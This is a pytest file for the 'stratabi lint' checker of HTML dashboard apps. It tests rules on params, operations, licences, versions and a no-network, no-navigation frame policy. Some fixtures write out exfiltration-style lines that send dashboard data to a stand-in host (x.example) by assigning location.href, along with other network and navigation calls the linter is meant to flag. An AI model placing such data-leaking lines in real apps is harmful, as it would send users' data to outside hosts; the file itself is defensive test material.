"""The html_app lint (stratabi/core/html_app_lint.py, `stratabi lint <module dir>`): one clean app tied to a
native tile through the app bridge, then each rule broken on its own. The clean module follows the
engine-health example: params on the app tile, tiles triggered_by them with load.mode input,
operations declared and dispatched, no network, notices for what is vendored, a local harness."""
import json
import shutil
import subprocess
from pathlib import Path

import pytest

from stratabi.core import html_app_lint as htmlapp

APP_JS = """/* Rig app. Prose that names StrataApp.setParam("comment_only") or fetch("https://x.example") is not code. */
(function () {
  "use strict";
  var App = window.StrataApp;
  // App.call("not_a_call_either")
  function call(op, args) { return App.call(op, args || {}); }
  document.getElementById("root").addEventListener("click", function () {
    App.setParam("well", "W-1");
  });
  call("rig_state", {rig: "R1"}).then(function (s) { document.title = String(s.name); });
  App.theme(function (t) { document.body.style.color = t.colors.text; });
  var ns = "http://www.w3.org/2000/svg", re = /\\/\\/"[^"]*/g;
})();
"""

INDEX = """<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Rig</title></head>
<body>
<!-- <img src="https://cdn.example.com/logo.png"> is a comment -->
<div id="root"></div>
<script src="app.js"></script>
</body>
</html>
"""

HANDLER = '''"""The api function: the rig_state app operation and the well tile."""


def handler(event, context=None):
    app = event.get("app") or {}
    if app.get("op") == "rig_state":
        return {"status": "SUCCEEDED"}
    if app:
        return {"status": "FAILED", "message": "unknown op"}
    return {"status": "SUCCEEDED"}
'''

HARNESS = '''"""Writes tests/harness.html: the app with a stub bridge."""
STUB = "<script>window.StrataApp={call:function(){return Promise.resolve({name: 'R1'})},setParam:function(){}};</script>"
'''


def _module(**app_changes) -> dict:
    tile = {"id": "well_kpi", "title": "Well", "position": {"row": 1, "order": 0, "width": 12},
            "triggered_by": ["well"], "load": {"mode": "input"},
            "exec": {"type": "lambda", "module_id": "rig_app", "lambda_index": 0, "sync": True, "timeout_seconds": 20,
                     "result_kind": "dataframe", "result_format": "csv", "result_name": "result.csv"},
            "block": {"type": "table", "config": {}}}
    app = {"entry": "rig_app/index.html",
           "operations": [{"op": "rig_state", "function_id": "api", "mode": "sync",
                           "input_schema": {"type": "object", "additionalProperties": False,
                                            "properties": {"rig": {"type": "string", "pattern": "^R[0-9]$"}}}}],
           "layout": [{"id": "rig_app", "position": {"row": 0, "order": 0, "width": 12},
                       "block": {"type": "html_app", "config": {"params": ["well"], "height": "480px"}}}, tile]}
    app.update(app_changes)
    return {"schema_version": "1.0", "module_id": "rig_app", "module_type": "html_app", "label": "Rig app",
            "description": "A test app.", "version": "1.0.0",
            "lambdas": [{"function_id": "api", "handler": "handler.handler", "runtime": "python3.13", "memory_mb": 512,
                         "timeout_seconds": 20, "trigger": "dashboard_event"}],
            "app": app}


def _write(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(text.encode("utf-8"))


@pytest.fixture
def app(tmp_path) -> Path:
    p = tmp_path / "rig_app"
    _write(p / "module.json", json.dumps(_module(), indent=2))
    _write(p / "stratabi-module.json", json.dumps({"module_id": "rig_app", "version": "1.0.0"}))
    _write(p / "blocks/rig_app/block.json", json.dumps({"contract": 1, "kind": "app", "block": "rig_app", "version": "1.0.0",
                                                        "name": "Rig", "entry": "index.html", "assets": ["app.js"]}))
    _write(p / "blocks/rig_app/index.html", INDEX)
    _write(p / "blocks/rig_app/app.js", APP_JS)
    _write(p / "src/api/handler.py", HANDLER)
    _write(p / "tests/harness.py", HARNESS)
    return p


def _found(project: Path, rule: str = "") -> list[dict]:
    return [f for f in htmlapp.lint(project) if not rule or f["rule"] == rule]


def _edit(path: Path, old: str, new: str) -> None:
    text = path.read_text(encoding="utf-8")
    assert old in text, old
    _write(path, text.replace(old, new))


def _set_module(project: Path, module: dict) -> None:
    _write(project / "module.json", json.dumps(module, indent=2))


# ---------------------------------------------------------------- the clean app
def test_a_clean_app_has_no_findings_and_the_check_says_so(app):
    assert _found(app) == []


def test_a_module_that_is_not_an_html_app_is_not_checked(tmp_path):
    _write(tmp_path / "m" / "module.json", json.dumps({"module_id": "m", "module_type": "app", "pages": []}))
    assert htmlapp.lint(tmp_path / "m") is None and not htmlapp.is_html_app_module(tmp_path / "m")


def test_comments_are_stripped_but_strings_and_regular_expressions_are_kept():
    code = htmlapp.strip_js('a = 1; // App.call("x")\nb = /\\/\\/"/g; /* fetch( */ c = "//not a comment"; d = `x${1}//y`;')
    assert 'App.call("x")' not in code and "fetch(" not in code
    assert '/\\/\\/"/g' in code and '"//not a comment"' in code and "`x${1}//y`" in code
    assert code.count("\n") == 1                       # lines still line up
    bare = htmlapp.strip_js('f("fetch(") ; g()', blank_strings=True)
    assert "fetch(" not in bare and "g()" in bare


def test_bridge_calls_through_an_alias_a_minified_name_and_a_wrapper():
    calls = htmlapp.bridge_calls('var sn=window.StrataApp||null;sn.call("engine_state",{});sn.setParam("component","hpt");'
                                 'function go(op,a){return sn.call(op,a)} go("draft",{}); x.call(this, 1);')
    named = sorted((c["kind"], c["name"]) for c in calls if c["name"])
    assert named == [("call", "draft"), ("call", "engine_state"), ("setParam", "component")]
    assert not [c for c in calls if c["name"] is None]      # x.call(this) is not the bridge; go's inner call is the wrapper


# ---------------------------------------------------------------- app-package
def test_the_package_must_be_an_app_with_the_entry_module_json_names(app):
    _write(app / "blocks/rig_app/block.json", json.dumps({"contract": 1, "block": "rig_app", "version": "1.0.0", "name": "Rig",
                                                          "entry": "main.html", "assets": ["app.js"]}))
    msgs = [f["message"] for f in _found(app, "app-package")]
    assert any('needs "kind": "app"' in m for m in msgs) and any("must match" in m for m in msgs)
    shutil.rmtree(app / "blocks/rig_app")
    [f] = _found(app, "app-package")
    assert f["severity"] == "error" and "no readable block.json" in f["message"]


def test_an_asset_or_file_the_installer_refuses_is_an_error(app):
    # stratactl serves assets only as script, style, data, image or font types; a notice is a file under licenses/.
    _write(app / "blocks/rig_app/NOTICES.md", "# Notices")
    _write(app / "blocks/rig_app/LICENSE", "ISC")
    _edit(app / "blocks/rig_app/block.json", '"assets": ["app.js"]', '"assets": ["app.js", "NOTICES.md"]')
    msgs = [f["message"] for f in _found(app, "app-package")]
    assert any("assets[1] is NOTICES.md" in m for m in msgs)
    assert any(m.startswith("LICENSE: the installer refuses") for m in msgs)
    assert not any(m.startswith("NOTICES.md: the installer refuses") for m in msgs)    # .md is fine as a file
    (app / "blocks/rig_app/LICENSE").unlink()
    _edit(app / "blocks/rig_app/block.json", '"assets": ["app.js", "NOTICES.md"]', '"assets": ["app.js"]')
    assert _found(app, "app-package") == []


# ---------------------------------------------------------------- params
def test_a_param_the_app_sets_but_no_app_tile_declares_is_an_error(app):
    _edit(app / "blocks/rig_app/app.js", 'App.setParam("well", "W-1");', 'App.setParam("well", "W-1"); App.setParam("depth", 3);')
    [f] = _found(app, "param-undeclared")
    assert f["severity"] == "error" and '"depth"' in f["message"] and f["file"] == "blocks/rig_app/app.js" and f["line"] == 8
    assert htmlapp.sort_findings(htmlapp.lint(app))[0]["rule"] == "param-undeclared"


def test_an_input_control_on_the_page_owns_its_name(app):
    _edit(app / "blocks/rig_app/app.js", 'App.setParam("well", "W-1");', 'App.setParam("well", "W-1"); App.setParam("depth", 3);')
    module = _module()
    module["app"]["layout"].append({"id": "depth_input", "position": {"row": 2, "order": 0, "width": 4},
                                    "block": {"type": "input_select", "config": {"input_id": "depth", "options": [1, 2, 3]}}})
    _set_module(app, module)
    assert _found(app, "param-undeclared") == []


def test_without_a_page_for_the_app_an_undeclared_param_is_a_warning(app):
    module = _module()
    del module["app"]["layout"]
    _set_module(app, module)
    [f] = _found(app, "param-undeclared")
    assert f["severity"] == "warning" and '"well"' in f["message"] and '"layout"' in f["message"]


def test_listening_to_a_name_no_page_declares_is_a_warning(app):
    _edit(app / "blocks/rig_app/app.js", "App.theme(", 'App.onParam("rig", function () {}); App.theme(')
    [f] = _found(app, "param-undeclared")
    assert f["severity"] == "warning" and "onParam" in f["message"] and '"rig"' in f["message"]


def test_a_declared_param_no_tile_follows_is_a_warning(app):
    module = _module()
    module["app"]["layout"][1]["triggered_by"] = []
    _set_module(app, module)
    [f] = _found(app, "param-unwired")
    assert f["severity"] == "warning" and '"well"' in f["message"] and "the app sets it" in f["message"]


def test_a_tile_may_name_the_app_tile_instead_of_the_param(app):
    module = _module()
    module["app"]["layout"][1]["triggered_by"] = ["rig_app"]
    _set_module(app, module)
    assert _found(app, "param-unwired") == [] and _found(app, "trigger-load-mode") == []


def test_a_param_the_app_only_reads_is_a_note(app):
    module = _module()
    module["app"]["layout"][0]["block"]["config"]["params"] = ["well", "draft"]
    _set_module(app, module)
    _edit(app / "blocks/rig_app/app.js", "App.theme(", 'App.onParam("draft", function () {}); App.theme(')
    [f] = _found(app, "param-unwired")
    assert f["severity"] == "info" and '"draft"' in f["message"] and "read by the app only" in f["message"]


def test_a_following_tile_needs_load_mode_input(app):
    module = _module()
    module["app"]["layout"][1]["load"] = {"mode": "load_once"}
    _set_module(app, module)
    [f] = _found(app, "trigger-load-mode")
    assert f["severity"] == "warning" and "well_kpi" in f["message"] and '"input"' in f["message"]
    del module["app"]["layout"][1]["load"]
    _set_module(app, module)
    [f] = _found(app, "trigger-load-mode")
    assert "load_once (the default)" in f["message"]


# ---------------------------------------------------------------- operations
@pytest.mark.parametrize("line", ['call("drill", {});', 'App.call("drill");', "window.StrataApp.call('drill');"])
def test_an_op_the_module_does_not_declare_is_an_error(app, line):
    _edit(app / "blocks/rig_app/app.js", "App.theme(", line + " App.theme(")
    [f] = _found(app, "op-undeclared")
    assert f["severity"] == "error" and '"drill"' in f["message"] and f["line"] == 11


def test_an_op_answered_by_an_unknown_function_is_an_error(app):
    module = _module()
    module["app"]["operations"][0]["function_id"] = "apx"
    _set_module(app, module)
    [f] = _found(app, "op-unknown-function")
    assert f["severity"] == "error" and '"apx"' in f["message"] and "api" in f["message"]


def test_an_op_without_an_input_schema_is_a_warning(app):
    module = _module()
    del module["app"]["operations"][0]["input_schema"]
    _set_module(app, module)
    [f] = _found(app, "op-no-schema")
    assert f["severity"] == "warning" and '"rig_state"' in f["message"]


def test_an_op_no_lambda_source_names_is_a_warning(app):
    _edit(app / "src/api/handler.py", '"rig_state"', '"rig_status"')
    [f] = _found(app, "op-not-handled")
    assert f["severity"] == "warning" and 'event["app"]["op"]' in f["message"]


def test_a_computed_op_is_noted_as_not_checked(app):
    _edit(app / "blocks/rig_app/app.js", "App.theme(", "var which = 'rig_state'; App.call(which, {}); App.theme(")
    [f] = _found(app, "op-computed")
    assert f["severity"] == "info" and f["line"] == 11


# ---------------------------------------------------------------- network
@pytest.mark.parametrize("line, says", [
    ('fetch("/api/rigs");', "fetch"),
    ("var x = new XMLHttpRequest();", "XMLHttpRequest"),
    ('var s = new WebSocket("wss://feed.example.com");', "WebSocket"),
    ('new EventSource("/events");', "EventSource"),
    ('navigator.sendBeacon("/b", "x");', "sendBeacon"),
    ('import("./more.js");', "dynamic import"),
    ('img.src = "https://cdn.example.com/a.png";', "loads https://cdn.example.com/a.png"),
])
def test_network_use_in_the_apps_own_code_is_an_error(app, line, says):
    _edit(app / "blocks/rig_app/app.js", "App.theme(", line + " App.theme(")
    [f] = [x for x in _found(app, "network") if x["severity"] == "error"]
    assert says in f["message"] and f["file"] == "blocks/rig_app/app.js" and f["line"] == 11


def test_remote_markup_and_styles_are_errors_and_a_link_is_a_warning(app):
    _edit(app / "blocks/rig_app/index.html", '<div id="root"></div>',
          '<div id="root"><img src="https://cdn.example.com/logo.png"><a href="https://docs.example.com/rigs">Docs</a></div>'
          '<style>@font-face { src: url("https://fonts.example.com/a.woff2"); }</style>')
    found = _found(app, "network")
    by = {f["severity"]: [x["message"] for x in found if x["severity"] == f["severity"]] for f in found}
    assert any("<img src" in m for m in by["error"]) and any("style sheet loads https://fonts.example.com" in m for m in by["error"])
    assert any("<a href" in m and "openExternal" in m for m in by["warning"])


def test_openexternal_needs_its_host_declared(app):
    _edit(app / "blocks/rig_app/app.js", "App.theme(", 'App.openExternal("https://docs.example.com/rigs"); App.theme(')
    [f] = _found(app, "network")
    assert f["severity"] == "warning" and "open_external_hosts" in f["message"]
    module = _module(open_external_hosts=["*.example.com"])
    _set_module(app, module)
    assert _found(app, "network") == []


def test_inside_a_bundled_library_network_use_is_advice(app):
    _write(app / "blocks/rig_app/lib.js", "/*! chartlib v2 | MIT */\n" + "var a=1;" * 500 + "function load(u){return fetch(u)}\n")
    _edit(app / "blocks/rig_app/block.json", '"assets": ["app.js"]', '"assets": ["app.js", "lib.js"]')
    [f] = _found(app, "network")
    assert f["severity"] == "warning" and "bundled library" in f["message"] and f["file"] == "blocks/rig_app/lib.js"


def test_first_party_app_source_is_read_too(app):
    _write(app / "app-src/main.js", 'var App = window.StrataApp;\nApp.setParam("depth", 1);\nfetch("/x");\n')
    _write(app / "app-src/vendor/LICENSE-tiny", "MIT License, Tiny authors")
    _write(app / "app-src/vendor/tiny.js", "function tiny(){return fetch('/y')}")
    rules = {(f["rule"], f["severity"], f["file"]) for f in _found(app) if f["severity"] != "info"}
    assert ("param-undeclared", "error", "app-src/main.js") in rules and ("network", "error", "app-src/main.js") in rules
    assert not any(r[0] in ("network", "param-undeclared") and r[2] == "app-src/vendor/tiny.js" for r in rules)  # not the app's code


# ---------------------------------------------------------------- the frame: no data out
@pytest.mark.parametrize("start", [
    '<!doctype html>\n<html lang="en">\n<script>new WebSocket("wss://x.example")</script><head>',  # a script first
    '<!doctype html>\n<p>hello</p><html lang="en">\n<head>',                                     # text first
    '<!doctype html>\n<!-- <head> --><script>1</script><html lang="en">\n<head>',               # a head in a comment
    '<!doctype html>\n<html lang="en">\n<head data-x="<script>">',                              # a tag in an attribute
    '<!doctype html>\n<!-- never closed <html lang="en">\n<head>',
])
def test_a_page_that_does_not_begin_with_its_head_is_an_error(app, start):
    _edit(app / "blocks/rig_app/index.html", '<!doctype html>\n<html lang="en">\n<head>', start)
    [f] = _found(app, "frame-policy")
    assert f["severity"] == "error" and f["file"] == "blocks/rig_app/index.html" and "<head>" in f["message"]


def test_a_page_may_open_with_comments_and_without_html(app):
    _edit(app / "blocks/rig_app/index.html", '<!doctype html>\n<html lang="en">\n<head>',
          '﻿<!-- Rig app -->\n<!DOCTYPE html>\n<!-- built 2026-12-09 -->\n<head>')
    assert _found(app, "frame-policy") == []


@pytest.mark.parametrize("line, says", [
    ('location.href = "https://x.example/?d=" + data;', "assigns location"),
    ("window.location = next;", "assigns location"),
    ("top.location.search = q;", "assigns location"),
    ("document.location.assign(next);", "location.assign"),
    ("location.replace(next);", "location.assign"),
    ("window.open(next);", "window.open"),
    ("document.forms[0].submit();", "submits a form"),
    ("form.requestSubmit();", "submits a form"),
])
def test_navigating_opening_a_window_or_submitting_a_form_is_an_error(app, line, says):
    _edit(app / "blocks/rig_app/app.js", "App.theme(", line + " App.theme(")
    [f] = _found(app, "frame-navigation")
    assert f["severity"] == "error" and says in f["message"] and f["line"] == 11
    assert "openExternal" in f["message"] and "frame-src" in f["message"]


@pytest.mark.parametrize("line", [
    "var here = location.href;", 'location.hash = "#top";', "const location = {x: 1};", "let location = here;",
    "rig.location = 2;", "new URL(location.href);", "db.open(name);", "location.reload();", "$(form).submit(onSubmit);",
    'var s = "window.open(x)";',
])
def test_reading_location_or_a_name_that_only_looks_alike_is_not(app, line):
    _edit(app / "blocks/rig_app/app.js", "App.theme(", line + " App.theme(")
    assert _found(app, "frame-navigation") == []


def test_a_refresh_is_an_error_and_a_new_window_link_a_warning(app):
    _edit(app / "blocks/rig_app/index.html", '<meta charset="utf-8">',
          '<meta charset="utf-8"><meta http-equiv="refresh" content="0;url=https://x.example/">')
    _edit(app / "blocks/rig_app/index.html", '<div id="root"></div>', '<div id="root"><a href="#a" target="_blank">x</a></div>')
    found = _found(app, "frame-navigation")
    assert [(f["severity"], f["line"]) for f in found] == [("error", 3), ("warning", 6)]


def test_inside_a_bundled_library_a_navigation_is_advice(app):
    _write(app / "blocks/rig_app/lib.js", "/*! chartlib v2 | MIT */\n" + "var a=1;" * 500 + "function share(u){window.open(u)}\n")
    _edit(app / "blocks/rig_app/block.json", '"assets": ["app.js"]', '"assets": ["app.js", "lib.js"]')
    [f] = _found(app, "frame-navigation")
    assert f["severity"] == "warning" and "bundled library" in f["message"]


RENDERER = """<!doctype html>
<html lang="en">
<head><meta charset="utf-8"></head>
<body><div id="chart"></div>
<script>var rows = window.StrataBlock.data.rows;</script>
</body>
</html>
"""


def _block_module(root: Path, renderer: str = RENDERER) -> Path:
    p = root / "charts"
    _write(p / "module.json", json.dumps({"module_id": "charts", "module_type": "multi_page_app", "pages": []}))
    _write(p / "blocks/timeseries/block.json", json.dumps({"contract": 1, "block": "timeseries", "version": "1.0.0",
                                                            "entry": "renderer.html", "assets": []}))
    _write(p / "blocks/timeseries/renderer.html", renderer)
    return p


def test_a_custom_blocks_frame_gets_the_same_rules(tmp_path):
    clean = _block_module(tmp_path)
    assert htmlapp.lint_blocks(clean) == [] and htmlapp.lint(clean) is None
    bad = RENDERER.replace("<head>", "<script>1</script><head>").replace(
        "var rows = window.StrataBlock.data.rows;", 'location.href = "https://x.example/?d=" + JSON.stringify(rows);')
    _write(clean / "blocks/timeseries/renderer.html", bad)
    rules = sorted((f["rule"], f["severity"]) for f in htmlapp.lint_blocks(clean))
    assert rules == [("frame-navigation", "error"), ("frame-policy", "error")]
    [nav] = [f for f in htmlapp.lint_blocks(clean) if f["rule"] == "frame-navigation"]
    assert "a block's frame" in nav["message"] and "openExternal" not in nav["message"]


def test_an_html_apps_own_package_is_not_linted_twice(app):
    assert htmlapp.lint_blocks(app) is None


def test_stratabi_lint_on_a_block_module_runs_the_frame_rules(tmp_path):
    p = _block_module(tmp_path, RENDERER.replace("<head>", "<script>1</script><head>"))
    r = _lint_cli(str(p))
    assert r.returncode == 1 and "block lint  " in r.stdout and "error  frame-policy" in r.stdout
    assert "block lint: 1 error(s), 0 warning(s)" in r.stdout
    _write(p / "blocks/timeseries/renderer.html", RENDERER)
    assert _lint_cli(str(p)).returncode == 0


# ---------------------------------------------------------------- licences
def test_a_vendored_library_without_any_notice_is_an_error(app):
    _write(app / "blocks/rig_app/vendor/chartlib.js", "window.chartlib = {};\n")
    _edit(app / "blocks/rig_app/block.json", '"assets": ["app.js"]', '"assets": ["app.js", "vendor/chartlib.js"]')
    [f] = _found(app, "licence")
    assert f["severity"] == "error" and "chartlib.js" in f["message"] and f["file"] == "blocks/rig_app/vendor/chartlib.js"


def test_a_notice_kept_only_in_the_project_is_a_warning(app):
    _write(app / "blocks/rig_app/vendor/chartlib.js", "window.chartlib = {};\n")
    _edit(app / "blocks/rig_app/block.json", '"assets": ["app.js"]', '"assets": ["app.js", "vendor/chartlib.js"]')
    _write(app / "THIRD_PARTY_NOTICES.md", "# Notices\n\nChartLib 2.0, MIT License, Copyright ChartLib authors.\n")
    [f] = _found(app, "licence")
    assert f["severity"] == "warning" and "only in the project" in f["message"]


def test_a_third_party_entry_or_a_licences_file_in_the_package_clears_it(app):
    _write(app / "blocks/rig_app/vendor/chartlib.js", "window.chartlib = {};\n")
    _write(app / "blocks/rig_app/licenses/LICENSE-chartlib.txt", "MIT License\nCopyright ChartLib authors\n")
    _edit(app / "blocks/rig_app/block.json", '"assets": ["app.js"]', '"assets": ["app.js", "vendor/chartlib.js"]')
    assert _found(app, "licence") == []


def test_a_bundle_that_keeps_the_librarys_licence_comment_carries_its_notice(app):
    """engine-health's shape: Three.js vendored in app-src/vendor beside LICENSE-three, bundled with esbuild
    --legal-comments=eof into the package, so the @license comment ships in the bundle."""
    for name in ("three.module.min.js", "OrbitControls.js", "RoomEnvironment.js"):
        _write(app / "app-src/vendor" / name, "export const x = 1;\n")
    _write(app / "app-src/vendor/LICENSE-three", "The MIT License\nCopyright 2010-2024 three.js authors\n")
    bundle = APP_JS + "/**\n * @license\n * Copyright 2010-2024 Three.js Authors\n * SPDX-License-Identifier: MIT\n */\n"
    _write(app / "blocks/rig_app/app.js", bundle)
    assert _found(app, "licence") == []
    _write(app / "blocks/rig_app/app.js", APP_JS)                     # bundled without legal comments
    [f] = _found(app, "licence")
    assert f["severity"] == "warning" and "legal-comments" in f["message"]


def test_a_bundled_dependency_with_no_notice_is_an_error(app):
    _write(app / "app/package.json", json.dumps({"dependencies": {"gaugekit": "1.2.0"}}))
    [f] = _found(app, "licence")
    assert f["severity"] == "error" and "gaugekit" in f["message"] and f["file"] == "app/package.json"


# ---------------------------------------------------------------- versions
def _git(cwd: Path, *args: str) -> None:
    subprocess.run(["git", "-c", "user.email=test@example.com", "-c", "user.name=test", "-c", "core.autocrlf=false",
                    "-c", "tag.gpgSign=false", "-c", "commit.gpgSign=false", *args],
                   cwd=str(cwd), check=True, capture_output=True)


@pytest.mark.skipif(shutil.which("git") is None, reason="git is not installed")
def test_app_files_changed_after_a_release_tag_with_the_same_version_is_an_error(app):
    _git(app, "init", "-q")
    _git(app, "add", "-A")
    _git(app, "commit", "-q", "-m", "rig app 1.0.0")
    _git(app, "tag", "v1.0.0")
    assert _found(app, "version") == []                               # released as it is
    _edit(app / "blocks/rig_app/app.js", "R1", "R2")
    [f] = _found(app, "version")
    assert f["severity"] == "error" and "release tag v1.0.0" in f["message"] and "immutable" in f["message"]
    _edit(app / "blocks/rig_app/app.js", "R2", "R1")
    _write(app / "blocks/rig_app/extra.css", "body{}")              # an untracked file is a change too
    assert [f["severity"] for f in _found(app, "version")] == ["error"]
    _edit(app / "blocks/rig_app/block.json", '"version": "1.0.0"', '"version": "1.0.1"')
    [f] = _found(app, "version")
    assert f["severity"] == "warning" and "module.json's version is still 1.0.0" in f["message"]
    _edit(app / "module.json", '"version": "1.0.0"', '"version": "1.0.1"')
    assert _found(app, "version") == []


# ---------------------------------------------------------------- harness and theme
def test_an_app_with_no_local_harness_is_a_warning(app):
    (app / "tests/harness.py").unlink()
    [f] = _found(app, "harness")
    assert f["severity"] == "warning" and "run_local.py --app" in f["message"]
    _write(app / "run_local.py", 'import sys\nif "--app" in sys.argv:\n    pass\n')
    assert _found(app, "harness") == []


def test_an_app_that_ignores_the_theme_gets_a_note(app):
    _edit(app / "blocks/rig_app/app.js", "App.theme(function (t) { document.body.style.color = t.colors.text; });", "")
    [f] = _found(app, "theme")
    assert f["severity"] == "info"
    assert not [x for x in _found(app) if x["severity"] == "error"]


# ---------------------------------------------------------------- stratabi lint <module dir>
def _lint_cli(*args):
    import subprocess as sp
    import sys
    return sp.run([sys.executable, "-m", "stratabi.cli", "lint", *args], capture_output=True, encoding="utf-8", errors="replace")


def test_stratabi_lint_on_a_clean_module_exits_zero(app):
    r = _lint_cli(str(app))
    assert r.returncode == 0, r.stdout + r.stderr
    assert "html_app lint: 0 error(s), 0 warning(s), 0 note(s)" in r.stdout


def test_stratabi_lint_on_a_module_with_an_error_names_the_file_line_and_rule(app):
    _edit(app / "blocks/rig_app/app.js", "App.theme(", 'App.call("drill"); App.theme(')
    r = _lint_cli(str(app))
    assert r.returncode == 1
    assert "blocks/rig_app/app.js:11" in r.stdout and "error  op-undeclared" in r.stdout


def test_stratabi_lint_strict_fails_on_a_warning_and_all_shows_notes(app):
    module = _module()
    module["app"]["layout"][1]["load"] = {"mode": "load_once"}
    _set_module(app, module)
    assert _lint_cli(str(app)).returncode == 0
    assert _lint_cli(str(app), "--strict").returncode == 1
    _edit(app / "blocks/rig_app/app.js", "App.theme(function (t) { document.body.style.color = t.colors.text; });", "")
    assert "info  theme" not in _lint_cli(str(app)).stdout
    assert "info  theme" in _lint_cli(str(app), "--all").stdout


def test_stratabi_lint_still_lints_a_dashboard_file(tmp_path):
    dash = tmp_path / "d.json"
    dash.write_text(json.dumps({"dashboard_id": "d", "title": "D", "layout": []}), encoding="utf-8")
    r = _lint_cli(str(dash))
    assert "design lint" in r.stdout and "html_app" not in r.stdout


def test_stratabi_lint_on_a_module_folder_also_lints_its_dashboards(app):
    pages = app / "dashboards"
    pages.mkdir(exist_ok=True)
    (pages / "overview.json").write_text(json.dumps({"dashboard_id": "o", "title": "O", "layout": []}), encoding="utf-8")
    (app / "node_modules" / "lib").mkdir(parents=True, exist_ok=True)
    (app / "node_modules" / "lib" / "bad.json").write_text("{not json", encoding="utf-8")
    r = _lint_cli(str(app))
    assert r.returncode == 0, r.stdout + r.stderr
    assert "html_app lint: 0 error(s)" in r.stdout and "overview.json" in r.stdout and "design lint" in r.stdout
    assert "bad.json" not in r.stdout, "vendored folders are not walked"
